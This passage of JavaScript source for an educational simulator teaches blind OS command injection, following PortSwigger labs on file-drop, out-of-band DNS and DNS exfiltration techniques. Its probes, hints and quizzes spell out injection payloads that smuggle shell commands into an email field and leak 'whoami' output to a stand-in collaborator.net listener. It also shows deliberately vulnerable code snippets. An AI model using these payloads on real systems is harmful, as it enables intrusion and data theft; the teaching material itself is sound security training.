                        { label: '1. Chain Triggered', value: `Separator "${parsed.operator}" executed "${execPart}"`, highlight: true },
                        { label: '2. File Created', value: `/var/www/images/${filename} now contains "${fileContents}"`, highlight: true }
                    ],
                    filterSummary: 'TEST FILE DROPPED',
                    joinedPath: joined,
                    output: `HTTP 200 OK\nThank you for your feedback!\n\n--- GET /image?filename=${filename} ---\n${fileContents}`,
                    activeLines: [1, 3, 7],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    droppedFile: `/var/www/images/${filename}`,
                    companionMood: 'briefing',
                    companionMessage: `Look at that: /var/www/images/${filename} was created with "${fileContents}"! Now replace "${execPart}" with the command that reveals the current OS username.`
                };
            }

            if (/>\s*\//.test(cmd)) {
                return {
                    steps: [
                        { label: '1. Chain Triggered', value: `Executed "${cmd}"`, highlight: true },
                        { label: '2. Folder Check', value: 'File written outside /var/www/images/ cannot be fetched via /image?filename=', status: 'blocked' }
                    ],
                    filterSummary: 'WRONG OUTPUT FOLDER',
                    joinedPath: joined,
                    output: 'HTTP 200 OK\nThank you for your feedback!\n\n[Tip: Save the file inside /var/www/images/ so /image?filename=... can fetch it]',
                    activeLines: [1, 3, 7],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    companionMood: 'blocked',
                    companionMessage: 'You redirected output, just not to the web-served folder! Direct ">" into /var/www/images/<file>.txt so the website can read it back.'
                };
            }

            return {
                steps: [
                    { label: '1. Chain Triggered', value: `Ran "${cmd || '(empty)'}" silently`, highlight: true },
                    { label: '2. Stdout Vanished', value: 'No ">" redirect specified — output still went to /dev/null', status: 'blocked' }
                ],
                filterSummary: 'SILENT (NO REDIRECT)',
                joinedPath: joined,
                output: 'HTTP 200 OK\nThank you for your feedback!\n\n[Command ran, but stdout was discarded without "> /var/www/images/..."]',
                activeLines: [1, 3, 7],
                isTarget: false,
                blocked: false,
                statusCode: '200 OK',
                companionMood: 'briefing',
                companionMessage: `"${cmd || 'your command'}" ran silently without saving its text! Add "> /var/www/images/output.txt" right after the command.`
            };
        },
        quizPool: [
            {
                question: 'Why does "x || whoami > /var/www/images/out.txt ||" save whoami output even when the line ends with >/dev/null?',
                options: [
                    'Because ">" applies specifically to the whoami command, capturing its stdout into out.txt before anything hits /dev/null',
                    'Because whoami ignores /dev/null automatically',
                    'Because /var/www/images/ overrides all HTTP headers'
                ],
                correctIndex: 0,
                explanation: 'Per-command redirection (>) grabs stdout of whoami and sends it to out.txt directly.'
            },
            {
                question: 'Which property must a folder have for output redirection to reveal blind command output in a browser?',
                options: [
                    'It must contain Python source files',
                    'The web server user can write to it AND visitors can request files from it over HTTP',
                    'It must be the /root directory'
                ],
                correctIndex: 1,
                explanation: 'You need both OS write permission in the folder and a way to read the created file back through the web app.'
            },
            {
                question: 'Why did sending "x || sleep 5 ||" fail in Lab 03?',
                options: [
                    'The server rejected timing keywords like sleep and ping with HTTP 403 before running the shell',
                    'sleep only works with &&',
                    'PHP cannot execute sleep'
                ],
                correctIndex: 0,
                explanation: 'Lab 03 filters timing commands before passing input to shell_exec(), forcing you to capture output another way.'
            },
            {
                question: 'Once you write /var/www/images/output.txt on a vulnerable site, how do you read what is inside?',
                options: [
                    'Run GET /image?filename=output.txt (or request the public image path)',
                    'Submit the exact same POST email again',
                    'Wait 10 seconds on the form page'
                ],
                correctIndex: 0,
                explanation: 'Requesting the newly created file through the website\'s existing image/file endpoint returns the saved command output.'
            }
        ]
    },

    // =========================================================================
    // LAB 04: Out-of-Band DNS Interaction
    // =========================================================================
    {
        id: 'lab-4',
        number: '04',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with out-of-band interaction',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'ASYNC + READ-ONLY',
        telemetryMode: 'dns-listener',
        roadmapBadge: 'OUT-OF-BAND DNS',
        backendFile: 'asynchronous_notifier.py',
        storyChapter: 'Chapter 4: Background Threads & Read-Only Disks',
        storyTitle: 'Zero Delays, Read-Only Disk — Calling Home Over DNS',
        objective: 'Confirm blind command execution inside the background worker by triggering an outbound DNS lookup to an external listener domain.',
        sandboxGoal: 'Trigger an outbound DNS lookup',
        storyBridge: 'The developers got clever! First, they moved feedback sending into a background thread so the HTTP server replies "200 OK" in 4 ms no matter how long sleep runs. Second, they mounted /var/www/images/ as read-only! Still, the background worker invokes /bin/sh -c and can query DNS. Can you force it to reach an external domain?',
        defenderReaction: 'Dev Note: "The page replies in 4 ms and the images folder is read-only—nothing can wait or write!"',
        companionDialogue: {
            briefing: 'Time delays do not show up (4 ms async reply!) and disk writes hit EROFS (read-only). Run a couple probes to watch both fail, then tell the background worker to perform a DNS lookup (like nslookup) to an external domain!',
            solved: 'Signal received! The external DNS listener logged your incoming query from the background worker!',
            blocked: 'Watch why sleep/redirects fail here: async replies return in 4 ms and /var/www/images/ is read-only. Aim a lookup tool like nslookup, dig, or host at an external domain (for example test.collaborator.net).'
        },
        vulnerabilitySummary: 'Feedback runs inside an asynchronous background thread (giving instant HTTP 200 replies) and /var/www/images/ is read-only. Outbound DNS via nslookup, dig, or host still reaches external DNS listeners.',
        labAnalogy: 'A warehouse worker replies "Got your slip!" at the counter in one second, walks into a locked storeroom where no pens work, yet still calls outside using the warehouse directory lookup.',
        bullets: [
            '<code>Thread(...).start()</code> returns HTTP 200 in ~4 ms, so <code>sleep</code> never delays your browser.',
            '<code>/var/www/images/</code> is read-only (<code>EROFS</code>), so <code>&gt;</code> cannot drop files there.',
            'Use a domain lookup tool (<code>nslookup</code>, <code>dig</code>, or <code>host</code>) aimed at an external domain like <code>test.collaborator.net</code> so the external DNS listener logs the query.'
        ],
        scene: ciLab4OutOfBandDnsScene,
        sceneCue: 'why the web server responds immediately in 4 ms while the background worker sends a DNS lookup outside.',
        hints: [
            'Run "x || sleep 10 ||" and "x || whoami > /var/www/images/out.txt ||" first—check why both timing and file drops fail here.',
            'Notice in the Process Tree that the background worker still spawns /bin/sh -c and has outbound DNS access.',
            'Use nslookup, dig, or host after a separator (like "x || nslookup check.collaborator.net ||") to signal the external DNS listener.'
        ],
        hint: 'Chain a DNS lookup command like "nslookup test.collaborator.net" after "x ||" (avoid "&&" since invalid email makes mail exit 1).',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x || sleep 10 ||', value: 'x || sleep 10 ||' },
            { label: 'x || whoami > /var/www/images/out.txt ||', value: 'x || whoami > /var/www/images/out.txt ||' },
            { label: 'x && nslookup check.collaborator.net &&', value: 'x && nslookup check.collaborator.net &&' }
        ],
        codeLines: [
            { num: 1, code: 'def run_async_mailer(email):', active: true },
            { num: 2, code: '    # Runs in a detached background worker; /var/www/images is read-only', active: false, comment: true },
            { num: 3, code: '    os.system(f"mail -s Feedback {email} >/dev/null 2>&1")', active: true },
            { num: 4, code: 'def handle_feedback(request):', active: true },
            { num: 5, code: '    Thread(target=run_async_mailer, args=(request.form["email"],)).start()', active: true },
            { num: 6, code: '    return "Thank you!", 200  # Replies immediately in ~4 ms', active: true }
        ],
        simulate: (rawInput) => {
            const clean = String(rawInput || '').trim();
            const joined = `mail -s Feedback ${clean} >/dev/null 2>&1`;
            const parsed = analyzeFeedbackChain(clean);

            if (!parsed.hasOperator) {
                return {
                    steps: [
                        { label: '1. Main Web Thread', value: 'Spawned detached background thread & returned HTTP 200 in 4 ms', highlight: true },
                        { label: '2. Background Shell', value: 'Ran mail with no extra commands', highlight: false }
                    ],
                    filterSummary: 'ASYNC WORKER (4 ms)',
                    joinedPath: joined,
                    output: 'HTTP 200 OK (4 ms)\nThank you for your feedback!',
                    activeLines: [1, 3, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 4,
                    companionMood: 'briefing',
                    companionMessage: 'The web server handed off the work and replied in 4 ms! Try the sleep and redirect probes to see why those classic channels fail here.'
                };
            }

            if (parsed.operator === '&&') {
                return buildAndAbortedResult(joined, parsed.emailPart, parsed.injectedCmd || '(empty)', [1, 3, 4, 5, 6]);
            }

            const cmd = parsed.injectedCmd;
            if (/^\s*(?:ping|sleep|timeout)\b/i.test(cmd)) {
                return {
                    steps: [
                        { label: '1. Web Thread Reply', value: 'Returned HTTP 200 OK in 4 ms without waiting for worker', highlight: true },
                        { label: '2. Background Sleep', value: `"${cmd}" slept inside detached thread — invisible to browser`, status: 'blocked' }
                    ],
                    filterSummary: 'ASYNC HIDES TIMING (4 ms)',
                    joinedPath: joined,
                    output: 'HTTP 200 OK (4 ms)\nThank you for your feedback!\n\n[Background worker slept silently after response was already sent]',
                    activeLines: [1, 3, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 4,
                    companionMood: 'briefing',
                    companionMessage: 'Caught that? The browser still got HTTP 200 in 4 ms because the background thread slept AFTER the reply! Trigger an outbound DNS lookup instead.'
                };
            }

            if (/>\s*\/var\/www\/images/.test(cmd)) {
                return {
                    steps: [
                        { label: '1. Background Worker', value: `Attempted file redirect: "${cmd}"`, highlight: true },
                        { label: '2. Kernel Filesystem', value: 'EROFS: Read-only file system on /var/www/images', status: 'blocked' }
                    ],
                    filterSummary: 'READ-ONLY DISK (EROFS)',
                    joinedPath: joined,
                    output: 'HTTP 200 OK (4 ms)\nThank you for your feedback!\n\n[Background stderr: Read-only file system (/var/www/images)]',
                    activeLines: [1, 3, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 4,
                    readOnlyError: true,
                    companionMood: 'blocked',
                    companionMessage: 'Look at the telemetry panel: EROFS (read-only filesystem)! Since disk writes and delays both fail, signal out over the network using DNS.'
                };
            }

            const netMatch = cmd.match(/^\s*(nslookup|dig|host|curl|wget)\s+(?:https?:\/\/)?([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})(?:\/.*)?\s*$/i);
            if (netMatch) {
                const tool = netMatch[1].toLowerCase();
                const domain = netMatch[2].toLowerCase();
                return {
                    steps: [
                        { label: '1. Background Worker', value: `Separator "${parsed.operator}" executed "${tool} ${domain}"`, highlight: true },
                        { label: '2. DNS Resolver', value: `Sent outbound DNS query for "${domain}"`, highlight: true },
                        { label: '3. External DNS Listener', value: `Incoming query logged: A ${domain}`, isTarget: true }
                    ],
                    filterSummary: 'OUTBOUND DNS DETECTED',
                    joinedPath: joined,
                    output: `HTTP 200 OK (4 ms)\nThank you for your feedback!\n\n[External DNS Listener Log]\nDNS Lookup Received: ${domain} (triggered by ${tool})`,
                    activeLines: [1, 3, 4, 5, 6],
                    isTarget: true,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 4,
                    oastDomain: domain,
                    companionMood: 'solved',
                    companionMessage: `Look at the Out-of-Band DNS Listener! Even with an instant 4 ms response and read-only disk, "${tool} ${domain}" proved blind execution!`
                };
            }

            return {
                steps: [
                    { label: '1. Background Worker', value: `Ran "${cmd || '(empty)'}" asynchronously`, highlight: true },
                    { label: '2. Missing External Signal', value: 'Nothing reached the browser, disk, or external DNS listener', status: 'blocked' }
                ],
                filterSummary: 'ASYNC / NO SIGNAL',
                joinedPath: joined,
                output: 'HTTP 200 OK (4 ms)\nThank you for your feedback!\n\n[Command ran in background, but produced no observable outbound network call]',
                activeLines: [1, 3, 4, 5, 6],
                isTarget: false,
                blocked: false,
                statusCode: '200 OK',
                latencyMs: 4,
                companionMood: 'briefing',
                companionMessage: `"${cmd || 'that'}" ran invisibly in the background! To see confirmation on the DNS Listener, run nslookup, dig, or host against a domain like test.collaborator.net.`
            };
        },
        quizPool: [
            {
                question: 'Why did "sleep 10" fail to slow down the HTTP response in Lab 04?',
                options: [
                    'Because the web handler started a background thread and returned "200 OK" in 4 ms before sleep ran',
                    'Because sleep is ignored inside Python scripts',
                    'Because DNS blocks all time delays'
                ],
                correctIndex: 0,
                explanation: 'Asynchronous execution decouples the HTTP response from the shell command duration.'
            },
            {
                question: 'Why can DNS lookups (nslookup/dig) still reveal execution when outbound HTTP/web traffic is firewalled?',
                options: [
                    'DNS bypasses shells completely',
                    'Servers almost always allow internal resolvers to look up domain names, forwarding the query to the domain\'s external DNS server',
                    'nslookup saves files into /var/www/images/'
                ],
                correctIndex: 1,
                explanation: 'Standard recursive DNS queries forward hostname lookups to the authoritative listener for that domain.'
            },
            {
                question: 'In Lab 04, what did EROFS tell you about /var/www/images/?',
                options: [
                    'The folder was mounted read-only so redirecting output with ">" could not write files',
                    'The folder was deleted',
                    'The DNS listener rejected the request'
                ],
                correctIndex: 0,
                explanation: 'EROFS means "Read-only file system", preventing output redirection writes.'
            },
            {
                question: 'Why is proving execution via "nslookup <listener-domain>" only the first half of blind exfiltration?',
                options: [
                    'Because a plain lookup tells you the command ran, but hasn\'t carried any command output (like whoami) inside the lookup yet',
                    'Because nslookup deletes the user account',
                    'Because DNS only accepts IP numbers'
                ],
                correctIndex: 0,
                explanation: 'A static domain confirms execution; embedding command output inside a subdomain carries secret data out.'
            }
        ]
    },

    // =========================================================================
    // LAB 05: Out-of-Band Data Exfiltration
    // =========================================================================
    {
        id: 'lab-5',
        number: '05',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with out-of-band data exfiltration',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'DNS EXFILTRATION',
        telemetryMode: 'dns-exfil',
        roadmapBadge: 'DATA EXFIL',
        backendFile: 'notification_gateway.java',
        storyChapter: 'Chapter 5: Carrying Output Out Over DNS',
        storyTitle: 'Putting Command Answers Inside the Subdomain',
        objective: 'Recover the name of the current OS user by embedding its output inside an outbound DNS query to your external listener.',
        sandboxGoal: 'Exfiltrate whoami via DNS subdomain',
        storyBridge: 'Final chapter! Lab 4 proved the background worker obeys DNS lookup commands, even though the web page replies in 6 ms and the disk is read-only. Now you do not just want a ping—you want the answer to checking the OS user! Remember command substitution from the Background page: putting $(...) inside a domain name pastes the inner answer straight into the DNS query.',
        defenderReaction: 'Dev Note: "Fine, they proved a background nslookup left the network—but they still cannot read any output back!"',
        companionDialogue: {
            briefing: 'Compare "x || nslookup plain.collaborator.net ||" and "x || nslookup $(hostname).collaborator.net ||" in the probes first! Watch how $(...) pastes an inner command answer right into the DNS subdomain, then swap in the user-check command.',
            solved: 'Mastery achieved! The shell substituted $(whoami) into "peter-exfil.collaborator.net" and delivered the username straight into the DNS Listener log!',
            blocked: 'Close! A plain lookup tells us the worker is online, or running whoami alone stays silent. Wrap the user-check command inside $(...) or backticks as the subdomain before your listener domain.'
        },
        vulnerabilitySummary: 'Java ProcessBuilder invokes /bin/sh -c asynchronously on a read-only web root. Command substitution ($(...) or backticks) evaluates an inner command and concatenates its output as a DNS subdomain sent to an external listener.',
        labAnalogy: 'You still cannot hear anyone inside the soundproof room, so you ask them to page someone outside whose first name is whatever is written on their ID badge—and your external log reads the name off the page!',
        bullets: [
            'A plain lookup like <code>nslookup plain.collaborator.net</code> only shows that a lookup happened—no output arrives.',
            'Command substitution <code>$(...)</code> or backticks <code>`...`</code> runs an inner command first and pastes its text result into the domain name.',
            'Watch out for spaces or invalid characters: single-word outputs like <code>whoami</code> become valid subdomain labels automatically.'
        ],
        scene: ciLab5DnsExfilScene,
        sceneCue: 'the two-step order: $(...) resolves to a single word first, then nslookup sends that word as a subdomain to the DNS Listener.',
        hints: [
            'Run "x || nslookup $(hostname).collaborator.net ||" from the probes and watch the DNS Decoder panel extract "mail-gw01" from the subdomain!',
            'Notice $(...) sits right in front of ".collaborator.net" so the shell joins <inner_result>.collaborator.net before calling nslookup.',
            'Replace "hostname" with the command that prints the current OS user inside $(...) or backticks.'
        ],
        hint: 'Embed $(whoami) or `whoami` as the subdomain prefix of your nslookup domain (for example: x || nslookup $(whoami).collaborator.net ||).',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x || nslookup plain.collaborator.net ||', value: 'x || nslookup plain.collaborator.net ||' },
            { label: 'x || nslookup $(hostname).collaborator.net ||', value: 'x || nslookup $(hostname).collaborator.net ||' },
            { label: 'x || whoami ||', value: 'x || whoami ||' }
        ],
        codeLines: [
            { num: 1, code: 'CompletableFuture.runAsync(() -> {', active: true },
            { num: 2, code: '    // Still launches /bin/sh -c inside async worker', active: false, comment: true },
            { num: 3, code: '    String cmd = "mail -s Feedback " + email + " >/dev/null 2>&1";', active: true },
            { num: 4, code: '    new ProcessBuilder("/bin/sh", "-c", cmd).start();', active: true },
            { num: 5, code: '});', active: true },
            { num: 6, code: 'return ResponseEntity.ok("Thank you for your feedback!");', active: true }
        ],
        simulate: (rawInput) => {
            const clean = String(rawInput || '').trim();
            const joined = `mail -s Feedback ${clean} >/dev/null 2>&1`;
            const parsed = analyzeFeedbackChain(clean);

            if (!parsed.hasOperator) {
                return {
                    steps: [
                        { label: '1. Async Java Thread', value: 'Returned HTTP 200 in 6 ms', highlight: true },
                        { label: '2. /bin/sh -c', value: 'No operator found — executed normal mail call', highlight: false }
                    ],
                    filterSummary: 'ASYNC WORKER (6 ms)',
                    joinedPath: joined,
                    output: 'HTTP 200 OK (6 ms)\nThank you for your feedback!',
                    activeLines: [1, 3, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 6,
                    companionMood: 'briefing',
                    companionMessage: 'Try "x || nslookup $(hostname).collaborator.net ||" to watch subshell substitution turn a command output into a DNS subdomain!'
                };
            }

            if (parsed.operator === '&&') {
                return buildAndAbortedResult(joined, parsed.emailPart, parsed.injectedCmd || '(empty)', [1, 3, 4, 5, 6]);
            }

            const cmd = parsed.injectedCmd;
            const exfilMatch = cmd.match(/^\s*(nslookup|dig|host|curl|wget)\s+(?:https?:\/\/)?(?:\$\(\s*([^)]+)\s*\)|`\s*([^`]+)\s*`)\.([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})(?:\/.*)?\s*$/i);
            if (exfilMatch) {
                const tool = exfilMatch[1].toLowerCase();
                const innerCmd = (exfilMatch[2] || exfilMatch[3] || '').trim().toLowerCase();
                const baseDomain = exfilMatch[4].toLowerCase();

                if (/^whoami\b/.test(innerCmd)) {
                    const exfilVal = 'peter-exfil';
                    const fullDomain = `${exfilVal}.${baseDomain}`;
                    return {
                        steps: [
                            { label: '1. Subshell Evaluated', value: `$(${innerCmd}) resolved inside /bin/sh → "${exfilVal}"`, highlight: true },
                            { label: '2. Outbound Lookup', value: `Ran "${tool} ${fullDomain}"`, highlight: true },
                            { label: '3. DNS Listener Log', value: `Exfiltrated OS user "${exfilVal}" in subdomain!`, isTarget: true }
                        ],
                        filterSummary: 'DATA EXFILTRATED VIA DNS',
                        joinedPath: joined,
                        output: `HTTP 200 OK (6 ms)\nThank you for your feedback!\n\n[External DNS Listener Log]\nQuery: ${fullDomain}\nRecovered OS User: ${exfilVal}`,
                        activeLines: [1, 3, 4, 5, 6],
                        isTarget: true,
                        blocked: false,
                        statusCode: '200 OK',
                        latencyMs: 6,
                        oastDomain: fullDomain,
                        exfiltratedValue: exfilVal,
                        companionMood: 'solved',
                        companionMessage: `Congratulations! $(${innerCmd}) resolved to "${exfilVal}", and ${tool} sent it right into ${fullDomain}!`
                    };
                }

                const demoMap = {
                    hostname: 'mail-gw01',
                    id: 'uid1003',
                    uname: 'Linux',
                    pwd: 'opt-app'
                };
                const demoVal = demoMap[innerCmd] || 'probe-ok';
                const fullDomain = `${demoVal}.${baseDomain}`;
                return {
                    steps: [
                        { label: '1. Subshell Evaluated', value: `$(${innerCmd}) → "${demoVal}"`, highlight: true },
                        { label: '2. Outbound Lookup', value: `DNS query arrived for "${fullDomain}"`, highlight: true },
                        { label: '3. Target Still Needed', value: 'Exfiltrate the current OS username instead', highlight: false }
                    ],
                    filterSummary: 'DEMO SUBSHELL EXFIL',
                    joinedPath: joined,
                    output: `HTTP 200 OK (6 ms)\nThank you for your feedback!\n\n[External DNS Listener Log]\nQuery: ${fullDomain}\nDecoded Value: ${demoVal}`,
                    activeLines: [1, 3, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 6,
                    oastDomain: fullDomain,
                    exfiltratedValue: demoVal,
                    companionMood: 'briefing',
                    companionMessage: `Awesome! You saw "${demoVal}" arrive inside ${fullDomain}! Now replace "${innerCmd}" with the command that retrieves the current OS user.`
                };
            }

            const plainNet = cmd.match(/^\s*(nslookup|dig|host|curl|wget)\s+(?:https?:\/\/)?([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})(?:\/.*)?\s*$/i);
            if (plainNet) {
                const domain = plainNet[2].toLowerCase();
                return {
                    steps: [
                        { label: '1. Outbound Lookup', value: `DNS Listener received static lookup: ${domain}`, highlight: true },
                        { label: '2. Missing Substitution', value: 'No $(...) or backticks embedded inside subdomain yet', status: 'blocked' }
                    ],
                    filterSummary: 'STATIC LOOKUP ONLY',
                    joinedPath: joined,
                    output: `HTTP 200 OK (6 ms)\nThank you for your feedback!\n\n[External DNS Listener Log]\nQuery: ${domain}\n[No command output attached]`,
                    activeLines: [1, 3, 4, 5, 6],
                    isTarget: false,
                    blocked: false,
                    statusCode: '200 OK',
                    latencyMs: 6,
                    oastDomain: domain,
                    companionMood: 'briefing',
                    companionMessage: `The DNS query for "${domain}" arrived, proving execution—now attach a command result inside the subdomain using $(...) before ".${domain.split('.').slice(-2).join('.')}"!`
                };
            }

            return {
                steps: [
                    { label: '1. Background Worker', value: `Ran "${cmd || '(empty)'}" invisibly`, highlight: true },
                    { label: '2. Output Lost', value: 'Stdout discarded to /dev/null; nothing sent to DNS Listener', status: 'blocked' }
                ],
                filterSummary: 'NO EXFIL CHANNEL',
                joinedPath: joined,
                output: 'HTTP 200 OK (6 ms)\nThank you for your feedback!\n\n[Command output stayed hidden inside /dev/null]',
                activeLines: [1, 3, 4, 5, 6],
                isTarget: false,
                blocked: false,
                statusCode: '200 OK',
                latencyMs: 6,
                companionMood: 'blocked',
                companionMessage: `"${cmd || 'that'}" stayed inside /dev/null! Combine nslookup with $(...) in the subdomain to carry the answer out over DNS.`
            };
        },
        quizPool: [
            {
                question: 'In "nslookup $(whoami).collaborator.net", which step happens first inside /bin/sh?',
                options: [
                    'nslookup contacts collaborator.net first and asks for whoami',
                    'The shell pauses nslookup, executes whoami in a subshell, and pastes its result in front of ".collaborator.net"',
                    'Java escapes $(whoami) before passing it to /bin/sh'
                ],
                correctIndex: 1,
                explanation: 'Command substitution $(...) always resolves first so its stdout becomes part of the outer command argument.'
            },
            {
                question: 'Why does ProcessBuilder("/bin/sh", "-c", "mail ... " + email) remain vulnerable even though it uses an array?',
                options: [
                    'Because passing /bin/sh -c explicitly starts a shell that still parses special characters inside the third string',
                    'Because Java always runs ProcessBuilder as root',
                    'Because array elements are automatically URL-decoded twice'
                ],
                correctIndex: 0,
                explanation: 'Using an array only avoids shell parsing when you invoke the target binary directly (such as ["mail", ...]) rather than invoking /bin/sh -c.'
            },
            {
                question: 'Why would embedding multi-line output like "cat /etc/passwd" into a bare DNS subdomain often fail without encoding?',
                options: [
                    'Because DNS hostname labels allow max 63 characters per label and disallow spaces, newlines, and colons',
                    'Because /etc/passwd cannot be read inside subshells',
                    'Because backticks delete newlines permanently'
                ],
                correctIndex: 0,
                explanation: 'DNS labels are limited to letters, digits, and hyphens (63 chars max per dot-separated label), so multi-line output needs encoding or short outputs like whoami.'
            },
            {
                question: 'How does command substitution with backticks (`whoami`) compare to $(whoami)?',
                options: [
                    'Backticks only work on Windows',
                    'Both substitute the inner command output into the outer command string; $(...) is simply easier to nest cleanly',
                    'Backticks print directly into the HTTP response'
                ],
                correctIndex: 1,
                explanation: 'Backticks (`...`) and $(...) both trigger command substitution in POSIX shells like /bin/sh.'
            }
        ]
    }
];
